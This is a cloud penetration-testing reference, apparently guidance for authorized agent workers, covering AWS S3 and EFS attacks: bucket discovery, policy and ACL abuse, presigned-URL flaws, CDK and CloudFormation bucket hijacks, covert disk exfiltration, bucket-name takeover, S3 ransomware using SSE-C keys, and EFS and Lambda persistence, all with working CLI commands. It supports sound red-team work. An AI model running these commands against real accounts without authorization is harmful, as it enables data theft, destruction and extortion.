
# Cloud AWS Object & File Storage — S3 and EFS

**Operator-provisioned:** `s3-account-search` is absent from the Exegol FULL image.
Check `command -v s3-account-search`; if missing, hand back the exact prerequisite.
**Operator-only recipe — workers do not run:** `pipx install s3-account-search`
in an isolated environment before the run (core.md §5).

**Operator-provisioned Python dependencies:** `boto3` are absent from the default Exegol FULL
`python3`. Check the interpreter that will run the procedure with `python3 -c "import boto3"` (or
the operator-supplied interpreter). If an import is missing, hand back the exact library and
interpreter prerequisite; workers never install it (core.md §5).

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
handle any dump/snapshot/query result as sensitive evidence per the engagement's
data-handling rules. Visible and disruptive: public bucket-policy/ACL changes,
RDS/Redshift snapshot sharing, `--publicly-accessible`, SageMaker
lifecycle/endpoint-config swaps. Read-only first.

## S3

### Enumeration

```bash
# Buckets, ACLs, policies
aws s3 ls
aws s3api list-buckets
aws s3api get-bucket-acl --bucket <bucket-name>
aws s3api get-bucket-policy --bucket <bucket-name>
aws s3api get-bucket-policy-status --bucket <bucket-name>   # is it public?

# List/download contents (with or without creds)
aws s3 ls s3://bucket-name --recursive [--no-sign-request]
aws s3api list-objects-v2 --bucket <bucket-name>
aws s3api list-object-versions --bucket <bucket-name>
aws s3 sync s3://<bucket>/ .                                 # download whole bucket

# Size a bucket
aws s3api list-objects --bucket BUCKETNAME --output json \
  --query "[sum(Contents[].Size), length(Contents[])]"
```

S3 supports five encryption models: **SSE-S3**
(AWS-managed key, no rotation control), **SSE-KMS** (CMK — rotatable,
auditable via CloudTrail, `kms:Decrypt` gates access), **SSE-C**
(customer-supplied key sent per-request, never stored by AWS — see the
ransomware variant below), **CSE-KMS** and **CSE-C** (client-side, KMS- or
customer-key-wrapped before upload). Athena can only query data encrypted
with SSE-S3, SSE-KMS, or CSE-KMS (not the C variants), and only within its
own region.

### Public/misconfigured bucket discovery (unauthenticated)

Discovery paths:

- **OSINT**: Wappalyzer, Burp spidering for `s3.amazonaws.com`/`<bucket>.s3.amazonaws.com` references, CNAME hunting (`resource.domain.com` → `bucket.s3.amazonaws.com`), buckets.grayhatwarfare.com for pre-indexed open buckets, [s3dns](https://github.com/olizimmermann/s3dns) for passive DNS-based bucket ID.
- **Brute-force**: generate permutations from company/domain names and known wordlists (S3Scanner, AWSBucketDump, CloudHunter, bucky), then mass-check:
  ```bash
  s3scanner -bucket-file wordlist.txt -threads 100 -json | jq -rR 'fromjson? | select(.bucket.exists==1) | .bucket.name'
  ```
- **Loot**: [BucketLoot](https://github.com/redhuntlabs/BucketLoot) auto-mines open buckets for secrets/PII.
- **Region discovery**: `dig`/`nslookup` the resolved IP for a `s3-website-<region>` hostname, or deliberately request the wrong region — S3 replies with a `PermanentRedirect` pointing at the correct endpoint.
- **Existence first, then public listing**: keep the two answers apart. `aws s3api head-bucket --bucket <name> --no-sign-request` (or `curl -I https://<name>.s3.amazonaws.com/`) returns `403` when the name exists and belongs to someone else and `404` when it does not exist in that partition; that only proves the name resolves. `aws s3 ls s3://<name> --no-sign-request` reaching an XML listing is the separate, stronger finding that anonymous `s3:ListBucket` is granted. A failed listing does not disprove existence.
- **Confirm openness**: browser or CLI — `Access Denied` (private) vs. an XML object listing (public).

```bash
aws s3 ls s3://flaws.cloud/ --no-sign-request --recursive [--region us-west-2]
```

**Account-ID / email fingerprinting from a bucket you can reach** (no need to own it):

```bash
# S3:ResourceAccount condition key leaks the owning account one digit at a time
# Operator-provisioned: check command -v s3-account-search; if missing, hand back.
s3-account-search arn:aws:iam::123456789012:role/s3_read s3://my-bucket

# Confirm a guessed owner account (Access Denied = wrong account)
curl -X GET "[bucketname].s3.amazonaws.com/" -H "x-amz-expected-bucket-owner: [account-id]"

```

Granting ACL permissions to an `AmazonCustomerByEmail` grantee errors out
only if the email is *not* tied to an AWS root account — a side channel for
confirming whether an email address owns an AWS account:

```python
s3_client.put_bucket_acl(Bucket=bucket_name, AccessControlPolicy={
    'Grants': [{'Grantee': {'EmailAddress': 'target@example.com', 'Type': 'AmazonCustomerByEmail'}, 'Permission': 'READ'}],
    'Owner': {'DisplayName': 'x', 'ID': '<your-canonical-id>'}
})
```

### Bucket policy / ACL abuse (privesc)

| Permissions | Abuse |
|---|---|
| `s3:PutBucketPolicy` | Rewrite the bucket policy to grant yourself (or `Principal: "*"`) full read/write/expose rights. Same-account only, or throws `The specified method is not allowed`. |
| `s3:GetBucketAcl`, `s3:PutBucketAcl` | Grant broader ACL access; works cross-account. Needs `WRITE_ACP` to update. |
| `s3:GetObjectAcl`, `s3:PutObjectAcl` (+`PutObjectVersionAcl`) | Same, at the object (or object-version) level. |
| `s3:PutBucketCORS` | Set a permissive CORS policy (`AllowedOrigins: ["*"]`) so any attacker-controlled site can read authenticated-user responses served from the bucket — a pivot into session/account hijacking of a web app hosted on S3. |

```bash
aws s3api put-bucket-policy --policy file:///root/policy.json --bucket <bucket-name>
aws s3api put-bucket-acl --bucket <bucket-name> --access-control-policy file://acl.json
aws s3api put-bucket-cors --bucket <BUCKET_NAME> --cors-configuration '{"CORSRules":[{"AllowedOrigins":["*"],"AllowedMethods":["GET","PUT","POST"],"AllowedHeaders":["*"]}]}'
```

### Presigned and signed URLs

**Assumption:** whoever holds the link gets the one object the application meant for them, within the limits it checked.
**Signal:** a URL in an application's answer, redirect, bundle, log or ticket with a signed query:

| Query | Signed by |
|---|---|
| `X-Amz-Signature`, `X-Amz-Credential`, `X-Amz-Expires`; older `AWSAccessKeyId`, `Expires`, `Signature` | AWS, usually S3 |
| `Key-Pair-Id`, `Signature`, with `Expires` or `Policy` | CloudFront |
| `X-Goog-Signature`, `X-Goog-Credential` (starts with the signing service account's email, or an HMAC key's access ID) | GCS |
| `sig` with `sv` | Azure SAS: `skill_ref('cloud-azure-methodology', 'storage-blob')` |

**Read it first:** the URL carries the signer's permissions as they stand when it is used (identity, resource and session policies, SCP, RCP). `X-Amz-Credential` starts with the access key ID (`ASIA` is a temporary session; `aws sts get-access-key-info --access-key-id <id>` names the account). It lasts `X-Amz-Expires` seconds from `X-Amz-Date`, up to 7 days (on the older form read `Expires`, an epoch time), and no longer than the credential: it ends with the session (one hour at most for a chained role), or when the key is disabled or the right is removed. The signature fixes the method, bucket, key, query and the headers named in `X-Amz-SignedHeaders`.

**The application signs what the user names**

**Where:** endpoints taking `key`, `bucket`, `path`, `filePath` or a file name and answering with a URL or a redirect.
**Test:**
- With two test users, ask for a URL for the other one's object.
- Send an empty value, then `/` where that is refused, as the key, then as the bucket.
- Then `../` towards a marker you placed under another prefix: S3 takes `../` literally and refuses a key that climbs above its root, so it escapes only where the path is normalized before signing (`path.join`, `path.normalize`, `filepath.Join`, `os.path.normpath`, `new URL`, `URI.resolve`; AWS SDK for Go v1 unless `DisableRestProtocolURICleaning`; `@aws-sdk/cloudfront-signer` before 3.858.0).
- A path-style URL (`s3.<region>.amazonaws.com/<bucket>/<key>`) can reach another bucket the signer may read: one more `../` than the key's prefix has segments, then `<other-bucket>/<key>`.

**Proof:** the signed path names the other object or is empty, and the fetch returns it, or a `ListBucketResult` or `ListAllMyBucketsResult`. Fetch your own marker; from a listing keep the first page only.
**Not it:** `../` still in the signed path, with `NoSuchKey` or `AccessDenied`. `AccessDenied` on an empty path may mean only that the signer cannot list: the input is still unchecked. A signed URL edited by hand answers `SignatureDoesNotMatch`; `curl --path-as-is` keeps the client from rewriting one that holds `..`.

**Upload URLs**

**Test:** a presigned PUT bounds the size only when `content-length` is in `X-Amz-SignedHeaders`, a POST only when its decoded policy has `content-length-range`. Under your own key, upload a few bytes over the limit the application states, then delete the object. Type, ACL and overwrite tests: `skill_ref('web-business-logic', 'file-upload')` § Presigned upload URLs.

**A URL that leaked**

**Where:** bundles, proxy and CDN logs, CI artifacts, tickets, browser history, `Referer`. S3 access logs and CloudTrail redact `X-Amz-Signature`; do not expect a proxy to.
**Proof:** the unredacted signature with its expiry still ahead. A found URL is a recovered credential: use it only as the rules allow one.
Signing leaves no event; use is logged as the signer (CloudTrail S3 data events, `additionalEventData.AuthenticationMethod` `QueryString`).

**A URL a service signs for the caller**

**Where:** `lambda:GetFunction` returns `Code.Location`, a presigned URL.
**Test:** whether the caller's `aws:SourceIp` or session conditions follow it: on a function the engagement allows, call `get-function` from the allowed network, fetch the URL from outside it.
**Proof:** the code downloads outside the restriction.
**Siblings:** SageMaker presigned URLs (`references/analytics-ml.md`).

### S3-to-code-execution chains

**CloudFormation template-bucket hijack** — `s3:PutBucketNotification` +
`s3:PutObject`/`GetObject` over a `cf-templates-*` bucket lets an attacker
create an S3 event notification that fires a Lambda whenever a new template
lands, and swap the template's contents in the short window between upload
and deployment:

```json
{"Version":"2012-10-17","Statement":[
  {"Effect":"Allow","Action":["s3:PutBucketNotification","s3:GetBucketNotification","s3:PutObject","s3:GetObject"],
   "Resource":["arn:aws:s3:::cf-templates-*/*","arn:aws:s3:::cf-templates-*"]},
  {"Effect":"Allow","Action":"s3:ListAllMyBuckets","Resource":"*"}
]}
```
Automated by the Pacu module `cfn__resource_injection`.

**Service buckets under guessable names**

**Assumption:** a bucket under the name the account's service or tool expects is the account's own.
**Signal:** a role, stack or tool that writes to a name built from account and Region, and no such bucket in `aws s3 ls`.
**Where:**

| Name | Made by |
|---|---|
| `cf-templates-<hash>-<region>` | CloudFormation console, Service Catalog (one random hash per account, the same in all Regions: look for it in repositories, logs and tickets) |
| `cdk-<qualifier>-assets-<account>-<region>` | `cdk bootstrap`; default qualifier `hnb659fds` |
| `aws-glue-assets-<account>-<region>` | Glue |
| `sagemaker-<region>-<account>` | SageMaker |
| `aws-emr-studio-<account>-<region>` | EMR Studio |
| `aws-codestar-<region>-<account>` | CodeStar |

Third-party tools that build names the same way belong here too.
**Test:** `aws s3api head-bucket --bucket "<name>" --expected-bucket-owner "<account>"` per Region: `404` is a name anyone can take (before first use, or after a deletion), `403` a name that exists and is another account's, or the account's own without `s3:ListBucket` for you (compare `aws s3api list-buckets`). A service may add a suffix or ask for another name when it finds this one taken: test that before calling it exposed. Claiming the client's name from another account takes in what its service writes: sign-off, or show the behaviour between two accounts of your own.
**CDK:** `aws ssm get-parameter --name "/cdk-bootstrap/<qualifier>/version" --query Parameter.Value --output text`. At `20` or lower the file-publishing role has no condition on the bucket's account, and a newer CDK CLI leaves the bootstrap stack as it was. With the staging bucket gone and the roles still there, the next `cdk deploy` uploads templates to whoever holds the name and accepts the write, and the `cfn-exec` role (administrator by default) deploys what that bucket then serves.
**Proof:** the name is free, or another account's, while something in the account still writes to it.
**Not it:** an account-regional name (`<prefix>-<account>-<region>-an`), which only that account can create.
**Siblings:** from inside the account, any role with S3 write rights on `*` can change these buckets: read `AWSGlueServiceRole`, SageMaker execution roles, EMR Studio runtime roles and Ray's `ray-autoscaler-v1` for `AmazonS3FullAccess` or the same inline.

**General config-file poisoning** — many AWS/non-AWS services pull config
(EC2 user-data, Airflow DAGs, static site JS) from S3. `s3:PutObject` write
access to those objects gives code execution or account takeover in
whatever consumes them.

**Terraform state file abuse** — `.tfstate` files in S3 often contain
plaintext secrets and, if writable, `s3:PutObject` gives RCE in the next
`terraform apply` (usually as `AdministratorAccess`). Exploit detail lives
in `skill_ref('cicd-methodology', 'gitops-iac')` § Terraform; cross-reference
it if the target uses Terraform.

**AMI store-to-S3 covert disk exfiltration** — `ec2:CreateImage` +
`ec2:CreateStoreImageTask` exports a full EC2 instance disk as a single raw
object into an S3 bucket (same region), bypassing snapshot-sharing:

```bash
aws ec2 create-image --instance-id <i-victim> --name exfil-$(date +%s) --no-reboot --region $REGION
AMI_ID=<returned-id>
aws ec2 wait image-available --image-ids $AMI_ID --region $REGION
OBJKEY=$(aws ec2 create-store-image-task --image-id $AMI_ID --bucket $BUCKET --region $REGION --query ObjectKey --output text)
aws ec2 describe-store-image-tasks --image-ids $AMI_ID --region $REGION --query StoreImageTaskResults[0].StoreTaskState
```
Needs `ec2:CreateImage/CreateStoreImageTask/DescribeStoreImageTasks`, S3
write perms in-region, and a bucket policy trusting `vmie.amazonaws.com`.
`--no-reboot` is stealthier (crash-consistent, no downtime). Cleanup:
deregister the AMI, delete its snapshots, delete the object/bucket.

### Post-exploitation, exfiltration & destruction

- **`s3:RestoreObject`** — reactivate Glacier/Deep Archive objects (old
  backups, logs, secrets) for temporary access; combine with `GetObject` to
  pull the restored data.
- **`s3:Delete*`** — delete objects/versions/buckets outright: data loss,
  evidence destruction, backup compromise.
- **Global bucket-name takeover** — S3 names are globally unique. If a
  victim's automated writer (replication target, Firehose delivery stream,
  CloudWatch/SNS/WAF log sink) keeps pushing to a bucket you can empty and
  delete, recreate the same name in an attacker account to silently receive
  future deliveries without touching the upstream config:
  ```bash
  aws s3api get-bucket-replication --bucket <SOURCE_BUCKET>   # find delivery targets
  aws s3 rm s3://<BUCKET_NAME> --recursive && aws s3api delete-bucket --bucket <BUCKET_NAME>
  aws s3 mb s3://<BUCKET_NAME> --region <REGION>               # reclaim in attacker account
  ```
  Detect: alert on deletion of buckets referenced by replication rules/delivery streams, and on `NoSuchBucket` delivery failures followed by recreation.
- **S3 ransomware** — create/own a KMS key, make it world-encryptable
  (not decryptable), overwrite every object in a target bucket with a
  KMS-encrypted copy using that key, schedule the key's deletion (7-day
  countdown), drop a ransom note. Requires the target to lack Object
  Versioning + MFA-delete (or just Versioning without MFA-delete, which can
  be disabled first).
  - **SSE-C variant (Codefinger-style)**: rewrite objects with an
    attacker-supplied SSE-C key (AWS never stores it) — data is unreadable
    without a key only the attacker holds, and IAM permissions on the
    victim side are irrelevant:
    ```bash
    aws s3 cp ./file s3://<BUCKET>/<KEY> --sse-c AES256 --sse-c-key <BASE64_32_BYTES>
    ```
    Often paired with `s3:PutLifecycleConfiguration` to auto-expire
    noncurrent versions and remove the recovery path. Detect/mitigate:
    alert on `PutObject` with SSE-C headers, unexpected
    `PutBucketLifecycleConfiguration`, and sudden overwrite/version-delete
    spikes; prefer SSE-KMS/SSE-S3 by policy.
- **HTTP desync cache poisoning** — a parser inconsistency lets a response
  from one bucket get cached as belonging to another, enabling
  supply-chain-style compromise of pages served from S3.
- **Sensitive-data sweep** — readable buckets frequently contain Terraform
  state secrets, Airflow DAG code, or other pipeline artifacts; write
  access to the same lets you pivot into whatever consumes them.

### Persistence

- **KMS client-side-encryption key reuse**: if an object's wrapped
  data-encryption-key sits in S3 metadata and you hold `kms:Decrypt` on the
  wrapping CMK, you can recover the DEK and — because DEKs are often reused
  — decrypt other objects encrypted the same way.
- **ACL retention**: on buckets still using ACLs (pre "Bucket owner
  enforced" default), a principal able to write ACLs can grant themselves a
  standing grant; a principal able to flip Object Ownership can re-enable
  ACLs on a bucket that disabled them.

### Amazon Athena

Athena runs SQL over S3-resident data (and can encrypt query results
independently of the source data's encryption).

```bash
aws athena list-data-catalogs
aws athena list-databases --catalog-name <catalog-name>
aws athena list-table-metadata --catalog-name <catalog-name> --database-name <db-name>
aws athena list-query-executions
aws athena get-query-execution --query-execution-id <id>
aws athena get-query-results --query-execution-id <id>     # re-runs and returns results
aws athena start-query-execution --query-string "<query>"
```

## EFS

### Enumeration & mounting

EFS lives in a VPC; by default it's reachable from every subnet in that VPC
but gated by a security group requiring inbound NFS (2049) from the
client's SG.

```bash
aws efs describe-file-systems
aws efs describe-file-system-policy --file-system-id <id>
aws efs describe-mount-targets --file-system-id <id>
aws efs describe-access-points
sudo nmap -T4 -Pn -p 2049 --open 10.10.10.0/16   # scan wide — mount targets can be off-subnet
```

Mounting needs a machine in the VPC where you hold root: the pod has no SYS_ADMIN.

```bash
# Plain NFS mount (no file-system policy in place)
sudo mount -t nfs4 -o nfsvers=4.1,rsize=1048576,wsize=1048576,hard,timeo=600,retrans=2,noresvport <IP>:/ /efs

# IAM-authenticated mount (required if a file-system policy is attached)
sudo mount -t efs -o tls,iam <fs-id/DNS>:/ /efs/
sudo mount -t efs -o tls,iam,accesspoint=<ap-id> <fs-id/DNS> /efs/
```

**By default, anyone with network access can mount, read, write, and
access as root** — a file-system policy is what restricts this to
IAM-authorized principals. To resolve an EC2 network
interface's IP back to its EFS file system/mount target/access points
(useful when the root directory is restricted and you need the access-point
alternative path), cross-reference boto3 `describe_network_interfaces` with
`efs describe_mount_targets`.

### Privesc / unauthorized mount access

| Permission | Abuse |
|---|---|
| `elasticfilesystem:DeleteFileSystemPolicy` / `PutFileSystemPolicy` | Delete the restricting policy (falls back to default open access) or rewrite it to grant `Principal: "*"` `ClientMount`/`ClientWrite`/`ClientRootAccess`. |
| `elasticfilesystem:ClientMount`(+`ClientRootAccess`/`ClientWrite`) | Mount the EFS; root access and write need the extra grants respectively. |
| `elasticfilesystem:CreateMountTarget` | Create a mount target in your own subnet if none exists there yet. |
| `elasticfilesystem:ModifyMountTargetSecurityGroups` | Attach a security group that allows your traffic if a mount target exists but its SG blocks you. |

```bash
aws efs put-file-system-policy --file-system-id <fs-id> --policy file:///tmp/policy.json
aws efs create-mount-target --file-system-id <fs-id> --subnet-id <id> --security-groups <sg-id>
aws efs modify-mount-target-security-groups --mount-target-id <id> --security-groups <sg-id>
```

### Post-exploitation & persistence

- **`elasticfilesystem:DeleteMountTarget`/`DeleteFileSystem`** — disrupt or
  permanently destroy access/data.
- **`elasticfilesystem:UpdateFileSystem`** — degrade throughput/performance.
- **`CreateAccessPoint`/`DeleteAccessPoint`** — alter access control,
  potentially self-granting a new access path.
- **Persistence**: create (or repurpose) an access point rooted at `/` with
  `ClientRootAccess` granted via IAM, ideally bound to a service where
  you've already planted other persistence — gives a standing root-level
  path back into the file system.

### Cross-service chain: Lambda EFS mount injection

`lambda:UpdateFunctionConfiguration` on a VPC-enabled Lambda that can reach
an EFS mount target lets an attacker attach an *existing* Access Point to a
function that previously had no EFS access, then overwrite the function
code to list/read files under the mount — a path to shared secrets/config.

```bash
aws lambda update-function-configuration --function-name $TARGET_FN \
  --file-system-configs Arn=$EFS_AP_ARN,LocalMountPath=/mnt/ht --region $REGION
aws lambda update-function-code --function-name $TARGET_FN --zip-file fileb://reader.zip --region $REGION
aws lambda invoke --function-name $TARGET_FN /tmp/out.json --region $REGION
```
Needs `lambda:GetFunctionConfiguration/UpdateFunctionConfiguration/
UpdateFunctionCode/InvokeFunction` plus `efs:DescribeMountTargets` for
recon. Cleanup: reset `--file-system-configs []`.

## Next steps

- PassRole pattern behind SageMaker/Glue/RDS privesc → `references/iam-enumeration-privesc.md`; credential/role enum → `references/iam-enumeration.md`
- SageMaker/Glue as compute (IMDS theft, container escape) → `references/analytics-ml.md`
- DynamoDB Streams → `references/databases.md`; Kinesis/Firehose delivery chains → `references/streaming-mwaa.md`; SNS→Firehose bucket-name takeover → `references/messaging-integration.md`
- CloudTrail/GuardDuty data-event visibility + evasion → `references/security-detection-logging.md`, `references/security-detection-guardrails.md`
- Cloud AWS Databases — RDS, Redshift, DocumentDB, DynamoDB, ElastiCache → `references/databases.md`
- Cloud AWS Analytics & ML Data — SageMaker, Glue, Athena → `references/analytics-ml.md`
